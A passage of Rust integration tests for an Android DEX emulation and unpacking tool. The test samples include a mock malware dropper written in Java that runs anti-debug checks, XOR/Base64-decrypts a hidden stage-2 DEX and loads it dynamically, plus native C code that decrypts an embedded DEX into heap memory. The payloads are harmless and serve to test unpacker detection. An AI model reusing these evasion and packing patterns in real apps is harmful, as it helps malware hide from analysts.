            cli_s,
            "--method",
            method,
            "--arg",
            args[0],
            "--arg",
            args[1],
            "--json",
            "--no-jdk-helper",
        ]);
        assert_eq!(run_fp.code, 0, "stderr: {}", run_fp.stderr);
        let p_fp = dexrs_plugin::json::JsonValue::parse_compact(run_fp.stdout.trim()).unwrap();
        let got = p_fp
            .get("value")
            .and_then(|v| dexrs_plugin::WireValue::from_json(v).ok());
        assert_eq!(got, Some(want), "{method}: {}", run_fp.stdout);
    }
}

// ---------------------------------------------------------------------------
// Wave 13 Phase 2: ArtifactApkContext raw_resource/APK entries, --dump-artifacts,
// malware-dropper E2E unpacking, and live RunidbgBridge Java-VFS -> ARM64 open/read
// ---------------------------------------------------------------------------

#[cfg(feature = "vm")]
fn test_encode_base64(bytes: &[u8]) -> String {
    const ALPHA: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::with_capacity(bytes.len().div_ceil(3) * 4);
    let mut i = 0;
    while i + 3 <= bytes.len() {
        let t =
            (u32::from(bytes[i]) << 16) | (u32::from(bytes[i + 1]) << 8) | u32::from(bytes[i + 2]);
        out.push(char::from(ALPHA[((t >> 18) & 0x3f) as usize]));
        out.push(char::from(ALPHA[((t >> 12) & 0x3f) as usize]));
        out.push(char::from(ALPHA[((t >> 6) & 0x3f) as usize]));
        out.push(char::from(ALPHA[(t & 0x3f) as usize]));
        i += 3;
    }
    let rem = bytes.len() - i;
    if rem == 1 {
        let t = u32::from(bytes[i]) << 16;
        out.push(char::from(ALPHA[((t >> 18) & 0x3f) as usize]));
        out.push(char::from(ALPHA[((t >> 12) & 0x3f) as usize]));
        out.push('=');
        out.push('=');
    } else if rem == 2 {
        let t = (u32::from(bytes[i]) << 16) | (u32::from(bytes[i + 1]) << 8);
        out.push(char::from(ALPHA[((t >> 18) & 0x3f) as usize]));
        out.push(char::from(ALPHA[((t >> 12) & 0x3f) as usize]));
        out.push(char::from(ALPHA[((t >> 6) & 0x3f) as usize]));
        out.push('=');
    }
    out
}

#[cfg(all(feature = "vm", feature = "server"))]
#[test]
fn eval_cli_malware_dropper_vfs_reflection_thread_and_dump_artifacts() {
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for malware dropper E2E test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w13-malware-dropper");
    let Some(stage1_dex_path) = compile_java_to_dex(
        &scratch,
        "dropper-dex",
        "Dropper.java",
        r#"
package pkg;

import android.content.Context;
import android.os.Debug;
import dalvik.system.DexClassLoader;
import dalvik.system.InMemoryDexClassLoader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.lang.reflect.Method;
import java.nio.ByteBuffer;

public class Dropper {
    private static byte[] decrypted;

    private static byte[] readAll(InputStream in) throws Exception {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        byte[] buf = new byte[512];
        int n;
        while ((n = in.read(buf)) > 0) {
            baos.write(buf, 0, n);
        }
        in.close();
        return baos.toByteArray();
    }

    public static String unpack(Context ctx) throws Exception {
        // 1. Anti-debug checks (an app cannot read ro.debuggable: the default answers)
        if (Debug.isDebuggerConnected()) {
            return "detected:debugger";
        }
        Class<?> sp = Class.forName("android.os.SystemProperties");
        Method spGet = sp.getMethod("get", String.class, String.class);
        String dbg = (String) spGet.invoke(null, "ro.debuggable", "0");
        if (!"0".equals(dbg)) {
            return "detected:ro.debuggable=" + dbg;
        }

        // 2. Verify raw resource read via ArtifactApkContext::raw_resource + read_apk_entry
        byte[] rawCheck = readAll(ctx.getResources().openRawResource(0x7f010000));
        if (rawCheck.length != 8 || rawCheck[0] != 'R' || rawCheck[7] != '!') {
            return "bad:raw_resource";
        }

        // 3. Read Base64-encoded XOR stage-2 DEX from assets/stage2.dat and decode reflectively
        byte[] assetBytes = readAll(ctx.getAssets().open("stage2.dat"));
        String b64 = new String(assetBytes, "UTF-8");
        Class<?> b64Cls = Class.forName("android.util.Base64");
        Method dec = b64Cls.getMethod("decode", String.class, int.class);
        final byte[] encoded = (byte[]) dec.invoke(null, b64, Integer.valueOf(0));

        // 4. XOR decryption inside new Thread(Runnable).start()
        Thread worker = new Thread(new Runnable() {
            @Override
            public void run() {
                byte[] out = new byte[encoded.length];
                for (int i = 0; i < encoded.length; i++) {
                    out[i] = (byte) (encoded[i] ^ 0x5A);
                }
                decrypted = out;
            }
        });
        worker.start();
        worker.join();

        // 5. Write decrypted stage-2 DEX to new File(ctx.getFilesDir(), "stage2.dex")
        File outFile = new File(ctx.getFilesDir(), "stage2.dex");
        FileOutputStream fos = new FileOutputStream(outFile);
        fos.write(decrypted);
        fos.close();
        if (!outFile.exists() || outFile.length() != decrypted.length) {
            return "bad:vfs_file";
        }

        // 6. Dynamically load via BOTH InMemoryDexClassLoader and DexClassLoader
        ClassLoader parent = Dropper.class.getClassLoader();
        InMemoryDexClassLoader memCl = new InMemoryDexClassLoader(
            ByteBuffer.wrap(decrypted),
            parent
        );
        DexClassLoader fileCl = new DexClassLoader(
            outFile.getAbsolutePath(),
            ctx.getCacheDir().getAbsolutePath(),
            null,
            parent
        );
        if (memCl == null || fileCl == null) {
            return "bad:classloader";
        }

        return "unpacked:" + decrypted.length;
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    // Real valid stage-2 DEX (dex\n035\0 + valid Adler-32 checksum)
    let stage2_dex = build_single_int_return_dex(0x1337);
    assert!(stage2_dex.starts_with(b"dex\n035\0"));
    let xor_encoded: Vec<u8> = stage2_dex.iter().map(|&b| b ^ 0x5A).collect();
    let b64_payload = test_encode_base64(&xor_encoded);

    let stage1_dex = std::fs::read(&stage1_dex_path).unwrap();
    let manifest_bytes = build_synthetic_min_sdk_axml(26);
    let arsc_bytes = build_single_string_arsc(
        "com.example.manifestsdk",
        "stage2_raw",
        "res/raw/marker.bin",
    );
    let apk_path = scratch.join("dropper.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"AndroidManifest.xml", &manifest_bytes),
            (b"resources.arsc", &arsc_bytes),
            (b"classes.dex", &stage1_dex),
            (b"assets/stage2.dat", b64_payload.as_bytes()),
            (b"res/raw/marker.bin", b"RAW_OK!!"),
        ]),
    )
    .unwrap();
    let apk_s = apk_path.to_str().unwrap();

    // 1. JSON mode + --dump-artifacts
    let dump_dir = scratch.join("dumped_json");
    let run = dexrs([
        "eval",
        apk_s,
        "--dump-artifacts",
        dump_dir.to_str().unwrap(),
        "--json",
        "--no-jdk-helper",
        "--method",
        "Lpkg/Dropper;->unpack(Landroid/content/Context;)Ljava/lang/String;",
        "--arg",
        "unknown:Landroid/content/Context;",
    ]);
    assert_eq!(
        run.code, 0,
        "dropper eval failed:\nstdout: {}\nstderr: {}",
        run.stdout, run.stderr
    );
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "expected returned, raw: {}",
        run.stdout
    );
    let expected_ret = format!("unpacked:{}", stage2_dex.len());
    assert_eq!(
        dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap(),
        dexrs_plugin::WireValue::string(&expected_ret)
    );

    let artifacts = parsed
        .get("captured_artifacts")
        .expect("captured_artifacts must be present")
        .items();
    assert!(
        artifacts.len() >= 3,
        "expected DynamicDex (in-memory), DynamicDex (file), and VfsFile entries; got: {}",
        run.stdout
    );

    let expected_b64 = test_encode_base64(&stage2_dex);
    let mut saw_dynamic_dex_in_mem = false;
    let mut saw_dynamic_dex_file = false;
    let mut saw_vfs_file = false;

    for art in artifacts {
        let kind = art
            .get("kind")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .unwrap();
        let path = art
            .get("path")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .unwrap();
        let size = art
            .get("size")
            .and_then(dexrs_plugin::json::JsonValue::as_u64)
            .unwrap();
        let head_hex = art
            .get("head_hex")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .unwrap();
        let b64 = art
            .get("base64")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .unwrap();
        let dumped_path = art
            .get("dumped_path")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .unwrap();

        assert_eq!(size, stage2_dex.len() as u64);
        assert!(
            head_hex.starts_with("6465780a30333500"),
            "expected DEX magic in head_hex, got {head_hex}"
        );
        assert_eq!(b64, expected_b64);

        // Verify the dumped host file exists inside `dump_dir` with exact stage2_dex bytes!
        let host_path = PathBuf::from(&dumped_path);
        assert_eq!(host_path.parent(), Some(dump_dir.as_path()));
        assert!(
            host_path.extension().and_then(OsStr::to_str) == Some("dex"),
            "expected .dex extension on {}",
            host_path.display()
        );
        assert_eq!(std::fs::read(&host_path).unwrap(), stage2_dex);

        if kind == "dynamic_dex" && path.contains("in-memory-dex") {
            saw_dynamic_dex_in_mem = true;
        } else if kind == "dynamic_dex" && path.ends_with("/stage2.dex") {
            saw_dynamic_dex_file = true;
        } else if kind == "vfs_file" && path.ends_with("/stage2.dex") {
            saw_vfs_file = true;
        }
    }
    assert!(saw_dynamic_dex_in_mem, "missing in-memory DynamicDex");
    assert!(saw_dynamic_dex_file, "missing DexClassLoader DynamicDex");
    assert!(saw_vfs_file, "missing VfsFile stage2.dex");

    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        let mode = std::fs::metadata(&dump_dir).unwrap().permissions().mode() & 0o777;
        assert_eq!(mode, 0o700, "dump dir must be mode 0700, got {mode:o}");
    }

    // 2. Human output mode + --dump-artifacts prints `captured_artifacts:` with dumped host paths!
    let dump_dir_human = scratch.join("dumped_human");
    let human = dexrs([
        "eval",
        apk_s,
        "--dump-artifacts",
        dump_dir_human.to_str().unwrap(),
        "--no-jdk-helper",
        "--method",
        "Lpkg/Dropper;->unpack(Landroid/content/Context;)Ljava/lang/String;",
        "--arg",
        "unknown:Landroid/content/Context;",
    ]);
    assert_eq!(human.code, 0, "stderr: {}", human.stderr);
    assert!(
        human.stdout.contains("captured_artifacts:\n")
            && human.stdout.contains("dynamic_dex")
            && human.stdout.contains("vfs_file")
            && human.stdout.contains("head=6465780a30333500")
            && human.stdout.contains("-> "),
        "unexpected human output:\n{}",
        human.stdout
    );
}

#[cfg(all(feature = "vm", unix))]
#[test]
fn eval_cli_runidbg_reads_java_dropped_vfs_file() {
    let Ok(runidbg_cli) = dexrs::commands::runidbg::locate_runidbg_cli(None) else {
        eprintln!("skipped: runidbg-cli not available");
        return;
    };
    let Some(ndk_clang) = find_ndk_aarch64_clang() else {
        eprintln!("skipped: Android NDK aarch64-linux-android*-clang not available");
        return;
    };
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for runidbg VFS test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w13-runidbg-vfs");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "vfsdemo-dex",
        "VfsDemo.java",
        r#"
package pkg;

import android.content.Context;
import java.io.File;
import java.io.FileOutputStream;

public class VfsDemo {
    public static native String readKey(String path);

    public static String run(Context ctx) throws Exception {
        File keyFile = new File(ctx.getFilesDir(), "key.bin");
        FileOutputStream fos = new FileOutputStream(keyFile);
        fos.write("SECRET_FROM_JAVA_VFS".getBytes("UTF-8"));
        fos.close();
        System.loadLibrary("vfsdemo");
        return readKey(keyFile.getAbsolutePath());
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };

    let c_src = scratch.join("vfsdemo.c");
    std::fs::write(
        &c_src,
        r#"
#include <jni.h>
#include <fcntl.h>
#include <unistd.h>
#include <string.h>

static jstring native_read_key(JNIEnv *env, jclass cls, jstring path_j) {
    (void)cls;
    if (!path_j) {
        return (*env)->NewStringUTF(env, "ERR:null");
    }
    const char *path = (*env)->GetStringUTFChars(env, path_j, NULL);
    if (!path) {
        return (*env)->NewStringUTF(env, "ERR:chars");
    }
    int fd = open(path, O_RDONLY);
    (*env)->ReleaseStringUTFChars(env, path_j, path);
    if (fd < 0) {
        return (*env)->NewStringUTF(env, "ERR:open");
    }
    char buf[256];
    const char *prefix = "ARM64_READ:";
    size_t plen = strlen(prefix);
    memcpy(buf, prefix, plen);
    ssize_t n = read(fd, buf + plen, sizeof(buf) - plen - 1);
    close(fd);
    if (n < 0) {
        return (*env)->NewStringUTF(env, "ERR:read");
    }
    buf[plen + (size_t)n] = '\0';
    return (*env)->NewStringUTF(env, buf);
}

JNIEXPORT jint JNICALL JNI_OnLoad(JavaVM *vm, void *reserved) {
    (void)reserved;
    JNIEnv *env = NULL;
    if ((*vm)->GetEnv(vm, (void **)&env, JNI_VERSION_1_6) != JNI_OK) {
        return JNI_ERR;
    }
    jclass cls = (*env)->FindClass(env, "pkg/VfsDemo");
    if (!cls) {
        return JNI_ERR;
    }
    JNINativeMethod methods[] = {
        {"readKey", "(Ljava/lang/String;)Ljava/lang/String;", (void *)native_read_key},
    };
    if ((*env)->RegisterNatives(env, cls, methods, 1) != JNI_OK) {
        return JNI_ERR;
    }
    return JNI_VERSION_1_6;
}
"#,
    )
    .unwrap();

    let so_path = scratch.join("libvfsdemo.so");
    let cc_out = Command::new(&ndk_clang)
        .args(["-shared", "-fPIC", "-O2", "-o"])
        .arg(&so_path)
        .arg(&c_src)
        .output()
        .unwrap();
    assert!(
        cc_out.status.success(),
        "NDK clang failed compiling libvfsdemo.so: {}",
        String::from_utf8_lossy(&cc_out.stderr)
    );

    let dex_bytes = std::fs::read(&dex_path).unwrap();
    let so_bytes = std::fs::read(&so_path).unwrap();
    let apk_path = scratch.join("vfsdemo.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"classes.dex", &dex_bytes),
            (b"lib/arm64-v8a/libvfsdemo.so", &so_bytes),
        ]),
    )
    .unwrap();

    let run = dexrs([
        "eval",
        apk_path.to_str().unwrap(),
        "--runidbg-path",
        runidbg_cli.to_str().unwrap(),
        "--method",
        "Lpkg/VfsDemo;->run(Landroid/content/Context;)Ljava/lang/String;",
        "--arg",
        "unknown:Landroid/content/Context;",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(
        run.code, 0,
        "dexrs eval --runidbg VFS test failed:\nstdout: {}\nstderr: {}",
        run.stdout, run.stderr
    );
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "expected returned, got:\nstdout: {}\nstderr: {}",
        run.stdout,
        run.stderr
    );
    let val = dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap();
    assert_eq!(
        val,
        dexrs_plugin::WireValue::string("ARM64_READ:SECRET_FROM_JAVA_VFS")
    );

    // Also verify `key.bin` was captured in `captured_artifacts`!
    let arts = parsed
        .get("captured_artifacts")
        .expect("expected captured_artifacts for key.bin")
        .items();
    assert!(
        arts.iter().any(|a| {
            a.get("kind")
                .and_then(dexrs_plugin::json::JsonValue::as_string)
                .as_deref()
                == Some("vfs_file")
                && a.get("path")
                    .and_then(dexrs_plugin::json::JsonValue::as_string)
                    .is_some_and(|p| p.ends_with("/key.bin"))
                && a.get("base64")
                    .and_then(dexrs_plugin::json::JsonValue::as_string)
                    .as_deref()
                    == Some(test_encode_base64(b"SECRET_FROM_JAVA_VFS").as_str())
        }),
        "expected key.bin in captured_artifacts, got: {}",
        run.stdout
    );
}

#[cfg(all(feature = "vm", unix))]
#[test]
fn eval_cli_dump_artifacts_atomic_overwrite_trailing_dots_and_symlink_safety() {
    use std::os::unix::fs::symlink;

    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for --dump-artifacts CLI test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w13-dump-atomic");
    let Some(dex_path) = compile_java_to_dex(
        &scratch,
        "dump-safety-dex",
        "DumpSafety.java",
        r#"
package pkg;

import android.content.Context;
import java.io.File;
import java.io.FileOutputStream;

public class DumpSafety {
    public static int drop(Context ctx, String content) throws Exception {
        File f = new File(ctx.getFilesDir(), "foo.dex...");
        FileOutputStream fos = new FileOutputStream(f);
        byte[] bytes = content.getBytes("UTF-8");
        fos.write(bytes);
        fos.close();
        return bytes.length;
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let dex_s = dex_path.to_str().unwrap();

    // 1. First dump strips trailing dots (`foo.dex...` -> `00_vfs_file_foo.dex`).
    let dump_dir = scratch.join("out_dir");
    let run1 = dexrs([
        "eval",
        dex_s,
        "--dump-artifacts",
        dump_dir.to_str().unwrap(),
        "--json",
        "--no-jdk-helper",
        "--method",
        "Lpkg/DumpSafety;->drop(Landroid/content/Context;Ljava/lang/String;)I",
        "--arg",
        "unknown:Landroid/content/Context;",
        "--arg",
        "str:FIRST_PAYLOAD",
    ]);
    assert_eq!(run1.code, 0, "stderr: {}", run1.stderr);
    let expected_file = dump_dir.join("00_vfs_file_foo.dex");
    assert_eq!(std::fs::read(&expected_file).unwrap(), b"FIRST_PAYLOAD");

    // 2. Second dump atomically overwrites existing regular file cleanly.
    let run2 = dexrs([
        "eval",
        dex_s,
        "--dump-artifacts",
        dump_dir.to_str().unwrap(),
        "--json",
        "--no-jdk-helper",
        "--method",
        "Lpkg/DumpSafety;->drop(Landroid/content/Context;Ljava/lang/String;)I",
        "--arg",
        "unknown:Landroid/content/Context;",
        "--arg",
        "str:SECOND_PAYLOAD",
    ]);
    assert_eq!(run2.code, 0, "stderr: {}", run2.stderr);
    assert_eq!(std::fs::read(&expected_file).unwrap(), b"SECOND_PAYLOAD");

    // 3. Pre-existing symlink at destination file is rejected without following it!
    let victim = scratch.join("victim.txt");
    std::fs::write(&victim, b"DO_NOT_TOUCH").unwrap();
    std::fs::remove_file(&expected_file).unwrap();
    symlink(&victim, &expected_file).unwrap();

    let run_sym_file = dexrs([
        "eval",
        dex_s,
        "--dump-artifacts",
        dump_dir.to_str().unwrap(),
        "--json",
        "--no-jdk-helper",
        "--method",
        "Lpkg/DumpSafety;->drop(Landroid/content/Context;Ljava/lang/String;)I",
        "--arg",
        "unknown:Landroid/content/Context;",
        "--arg",
        "str:OVERWRITE_ATTEMPT",
    ]);
    assert_ne!(run_sym_file.code, 0, "symlink destination must fail");
    assert_eq!(
        std::fs::read(&victim).unwrap(),
        b"DO_NOT_TOUCH",
        "symlink target must never be modified"
    );

    // 4. Symlink parent directory component is rejected without creating subdirectories inside it!
    let outside = scratch.join("outside");
    std::fs::create_dir_all(&outside).unwrap();
    let sym_parent = scratch.join("sym_parent");
    symlink(&outside, &sym_parent).unwrap();
    let through_sym = sym_parent.join("nested_out");

    let run_sym_parent = dexrs([
        "eval",
        dex_s,
        "--dump-artifacts",
        through_sym.to_str().unwrap(),
        "--json",
        "--no-jdk-helper",
        "--method",
        "Lpkg/DumpSafety;->drop(Landroid/content/Context;Ljava/lang/String;)I",
        "--arg",
        "unknown:Landroid/content/Context;",
        "--arg",
        "str:THROUGH_SYM_PARENT",
    ]);
    assert_ne!(
        run_sym_parent.code, 0,
        "symlink parent directory must be rejected"
    );
    assert!(
        !outside.join("nested_out").exists(),
        "nested_out must never be created inside symlink target"
    );
}

#[cfg(all(feature = "vm", feature = "server", unix))]
#[test]
fn eval_cli_runidbg_mounts_base_apk_and_recovers_guest_heap_dex() {
    use std::fmt::Write as _;

    let Ok(runidbg_cli) = dexrs::commands::runidbg::locate_runidbg_cli(None) else {
        eprintln!("skipped: runidbg-cli not available");
        return;
    };
    let Some(ndk_clang) = find_ndk_aarch64_clang() else {
        eprintln!("skipped: Android NDK aarch64-linux-android*-clang not available");
        return;
    };
    if find_test_android_jar().is_none() {
        eprintln!("skipped: android.jar not available for runidbg base.apk + guest-heap DEX test");
        return;
    }

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-w14a-runidbg-heapdex");

    // 1. Compile a real valid stage-2 DEX (`dex\n035\0` with valid Adler-32 checksum).
    let Some(stage2_dex_path) = compile_java_to_dex(
        &scratch,
        "stage2-heap-dex",
        "Stage2Payload.java",
        r#"
package stage2;

public class Stage2Payload {
    public static String secret() {
        return "STAGE2_HEAP_UNPACKED_OK";
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let stage2_dex = std::fs::read(&stage2_dex_path).unwrap();
    assert!(
        stage2_dex.starts_with(b"dex\n03"),
        "expected real dex\\n03x stage-2 DEX"
    );

    // 2. Compile stage-1 loader DEX exercising the full ART ClassLoader -> DexPathList ->
    //    DexFile contract and passing the live DexFile into ARM64 `interface5(Object)`!
    let Some(stage1_dex_path) = compile_java_to_dex(
        &scratch,
        "stage1-loader-dex",
        "HeapDexLoader.java",
        r#"
package pkg;

import android.content.Context;
import java.lang.reflect.Field;

public class HeapDexLoader {
    public static native String interface5(Object dexFile);

    public static String run(Context ctx) throws Exception {
        System.loadLibrary("heapdex");
        ClassLoader cl = ctx.getClassLoader();
        Field fPathList = Class.forName("dalvik.system.BaseDexClassLoader").getDeclaredField("pathList");
        fPathList.setAccessible(true);
        Object pathList = fPathList.get(cl);
        Field fElems = pathList.getClass().getDeclaredField("dexElements");
        fElems.setAccessible(true);
        Object[] elems = (Object[]) fElems.get(pathList);
        Field fDex = elems[0].getClass().getDeclaredField("dexFile");
        fDex.setAccessible(true);
        Object dexFile = fDex.get(elems[0]);
        return interface5(dexFile);
    }
}
"#,
    ) else {
        eprintln!("skipped: javac or d8 not available");
        return;
    };
    let stage1_dex = std::fs::read(&stage1_dex_path).unwrap();

    // 3. XOR-encrypt stage-2 DEX (key 0x5A) so plaintext `dex\n` NEVER exists in libheapdex.so!
    let xor_key: u8 = 0x5A;
    let mut enc_array = String::with_capacity(stage2_dex.len() * 6);
    for (idx, &b) in stage2_dex.iter().enumerate() {
        if idx > 0 {
            enc_array.push_str(", ");
        }
        if idx % 16 == 0 {
            enc_array.push('\n');
        }
        let _ = write!(enc_array, "0x{:02x}", b ^ xor_key);
    }

    let c_src = scratch.join("heapdex.c");
    std::fs::write(
        &c_src,
        format!(
            r#"
#include <jni.h>
#include <fcntl.h>
#include <unistd.h>
#include <stdlib.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>

static const uint8_t ENC_DEX[] = {{{enc_array}}};
static void *g_unpacked_dex = NULL;

static jstring native_interface5(JNIEnv *env, jclass cls, jobject dex_file) {{
    (void)cls;
    if (!dex_file) {{
        return (*env)->NewStringUTF(env, "ERR:null_dex_file");
    }}
    jclass df_cls = (*env)->GetObjectClass(env, dex_file);
    if (!df_cls) {{
        return (*env)->NewStringUTF(env, "ERR:get_df_cls");
    }}
    jfieldID fid_name = (*env)->GetFieldID(env, df_cls, "mFileName", "Ljava/lang/String;");
    if (!fid_name) {{
        return (*env)->NewStringUTF(env, "ERR:fid_mFileName");
    }}
    jstring apk_path_j = (jstring)(*env)->GetObjectField(env, dex_file, fid_name);
    if (!apk_path_j) {{
        return (*env)->NewStringUTF(env, "ERR:null_path");
    }}
    const char *apk_path = (*env)->GetStringUTFChars(env, apk_path_j, NULL);
    if (!apk_path) {{
        return (*env)->NewStringUTF(env, "ERR:get_chars");
    }}
    // Android 11+ randomized install dir, derived deterministically from the package name.
    int expected_pkg = (strcmp(apk_path, "/data/app/~~6zsjboyDh_4KGp1SjzRNaA==/com.heapdex.test-b4UV3X6s_RlHyVGFCX5jbw==/base.apk") == 0);
    int fd = open(apk_path, O_RDONLY);
    (*env)->ReleaseStringUTFChars(env, apk_path_j, apk_path);
    if (!expected_pkg) {{
        if (fd >= 0) close(fd);
        return (*env)->NewStringUTF(env, "ERR:unexpected_path");
    }}
    if (fd < 0) {{
        return (*env)->NewStringUTF(env, "ERR:open_pkg_apk");
    }}
    uint8_t magic[4] = {{0, 0, 0, 0}};
    ssize_t n = read(fd, magic, sizeof(magic));
    close(fd);
    if (n != 4 || magic[0] != 'P' || magic[1] != 'K' || magic[2] != 0x03 || magic[3] != 0x04) {{
        return (*env)->NewStringUTF(env, "ERR:bad_zip_magic");
    }}

    // The library lies in the app's nativeLibraryDir and nowhere else.
    int lib = open("/data/app/~~6zsjboyDh_4KGp1SjzRNaA==/com.heapdex.test-b4UV3X6s_RlHyVGFCX5jbw==/lib/arm64/libheapdex.so", O_RDONLY);
    if (lib < 0 || read(lib, magic, sizeof(magic)) != 4 || magic[1] != 'E') {{
        return (*env)->NewStringUTF(env, "ERR:own_library");
    }}
    close(lib);
    if (open("/data/local/tmp/libheapdex.so", O_RDONLY) >= 0) {{
        return (*env)->NewStringUTF(env, "ERR:library_copy");
    }}

    // Enumerate classes via DexFile.entries() -> Enumeration hasMoreElements / nextElement!
    jmethodID mid_entries = (*env)->GetMethodID(env, df_cls, "entries", "()Ljava/util/Enumeration;");
    if (!mid_entries) {{
        return (*env)->NewStringUTF(env, "ERR:mid_entries");
    }}
    jobject en = (*env)->CallObjectMethod(env, dex_file, mid_entries);
    if (!en) {{
        return (*env)->NewStringUTF(env, "ERR:null_enum");
    }}
    jclass enum_cls = (*env)->GetObjectClass(env, en);
    jmethodID mid_has = (*env)->GetMethodID(env, enum_cls, "hasMoreElements", "()Z");
    jmethodID mid_next = (*env)->GetMethodID(env, enum_cls, "nextElement", "()Ljava/lang/Object;");
    jboolean has = (*env)->CallBooleanMethod(env, en, mid_has);
    if (!has) {{
        return (*env)->NewStringUTF(env, "ERR:empty_entries");
    }}
    jstring first_cls_j = (jstring)(*env)->CallObjectMethod(env, en, mid_next);
    if (!first_cls_j) {{
        return (*env)->NewStringUTF(env, "ERR:null_entry");
    }}
    const char *first_cls = (*env)->GetStringUTFChars(env, first_cls_j, NULL);
    int matched_cls = (first_cls && strcmp(first_cls, "pkg.HeapDexLoader") == 0);
    (*env)->ReleaseStringUTFChars(env, first_cls_j, first_cls);
    if (!matched_cls) {{
        return (*env)->NewStringUTF(env, "ERR:wrong_entry");
    }}

    // Decrypt the real stage-2 DEX strictly into ARM64 guest heap (never returned to Java!).
    size_t dex_len = sizeof(ENC_DEX);
    uint8_t *buf = (uint8_t *)malloc(dex_len);
    if (!buf) {{
        return (*env)->NewStringUTF(env, "ERR:malloc");
    }}
    for (size_t i = 0; i < dex_len; i++) {{
        buf[i] = ENC_DEX[i] ^ 0x5Au;
    }}
    g_unpacked_dex = buf;

    char out[64];
    snprintf(out, sizeof(out), "art_ok:%zu", dex_len);
    return (*env)->NewStringUTF(env, out);
}}

JNIEXPORT jint JNICALL JNI_OnLoad(JavaVM *vm, void *reserved) {{
    (void)reserved;
    JNIEnv *env = NULL;
    if ((*vm)->GetEnv(vm, (void **)&env, JNI_VERSION_1_6) != JNI_OK) {{
        return JNI_ERR;
    }}
    jclass cls = (*env)->FindClass(env, "pkg/HeapDexLoader");
    if (!cls) {{
        return JNI_ERR;
    }}
    JNINativeMethod methods[] = {{
        {{"interface5", "(Ljava/lang/Object;)Ljava/lang/String;", (void *)native_interface5}},
    }};
    if ((*env)->RegisterNatives(env, cls, methods, 1) != JNI_OK) {{
        return JNI_ERR;
    }}
    return JNI_VERSION_1_6;
}}
"#
        ),
    )
    .unwrap();

    let so_path = scratch.join("libheapdex.so");
    let cc_out = Command::new(&ndk_clang)
        .args(["-shared", "-fPIC", "-O2", "-o"])
        .arg(&so_path)
        .arg(&c_src)
        .output()
        .unwrap();
    assert!(
        cc_out.status.success(),
        "NDK clang failed compiling libheapdex.so: {}",
        String::from_utf8_lossy(&cc_out.stderr)
    );

    let so_bytes = std::fs::read(&so_path).unwrap();
    let manifest_bytes = build_synthetic_pkg_axml("com.heapdex.test", 26);
    let apk_path = scratch.join("heapdex.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"AndroidManifest.xml", &manifest_bytes),
            (b"classes.dex", &stage1_dex),
            (b"lib/arm64-v8a/libheapdex.so", &so_bytes),
        ]),
    )
    .unwrap();

    let out_dir = scratch.join("dumped_artifacts");
    let run = dexrs([
        "eval",
        apk_path.to_str().unwrap(),
        "--runidbg",
        "--runidbg-path",
        runidbg_cli.to_str().unwrap(),
        "--dump-artifacts",
        out_dir.to_str().unwrap(),
        "--json",
        "--no-jdk-helper",
        "--method",
        "Lpkg/HeapDexLoader;->run(Landroid/content/Context;)Ljava/lang/String;",
        "--arg",
        "unknown:Landroid/content/Context;",
    ]);
    assert_eq!(
        run.code, 0,
        "dexrs eval --runidbg base.apk + guest-heap DEX test failed:\nstdout: {}\nstderr: {}",
        run.stdout, run.stderr
    );

    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "expected returned, got:\nstdout: {}\nstderr: {}",
        run.stdout,
        run.stderr
    );
    let val = dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap();
    let expected_ret = format!("art_ok:{}", stage2_dex.len());
    assert_eq!(
        val,
        dexrs_plugin::WireValue::string(&expected_ret),
        "expected ART DexFile + base.apk verification `{expected_ret}`, got {val:?}"
    );

    let arts = parsed
        .get("captured_artifacts")
        .expect("expected captured_artifacts with recovered guest-heap DEX")
        .items();
    let recovered = arts
        .iter()
        .find(|a| {
            a.get("kind")
                .and_then(dexrs_plugin::json::JsonValue::as_string)
                .as_deref()
                == Some("dynamic_dex")
                && a.get("path")
                    .and_then(dexrs_plugin::json::JsonValue::as_string)
                    .is_some_and(|p| {
                        p.starts_with("runidbg-mem-0x")
                            && std::path::Path::new(&p)
                                .extension()
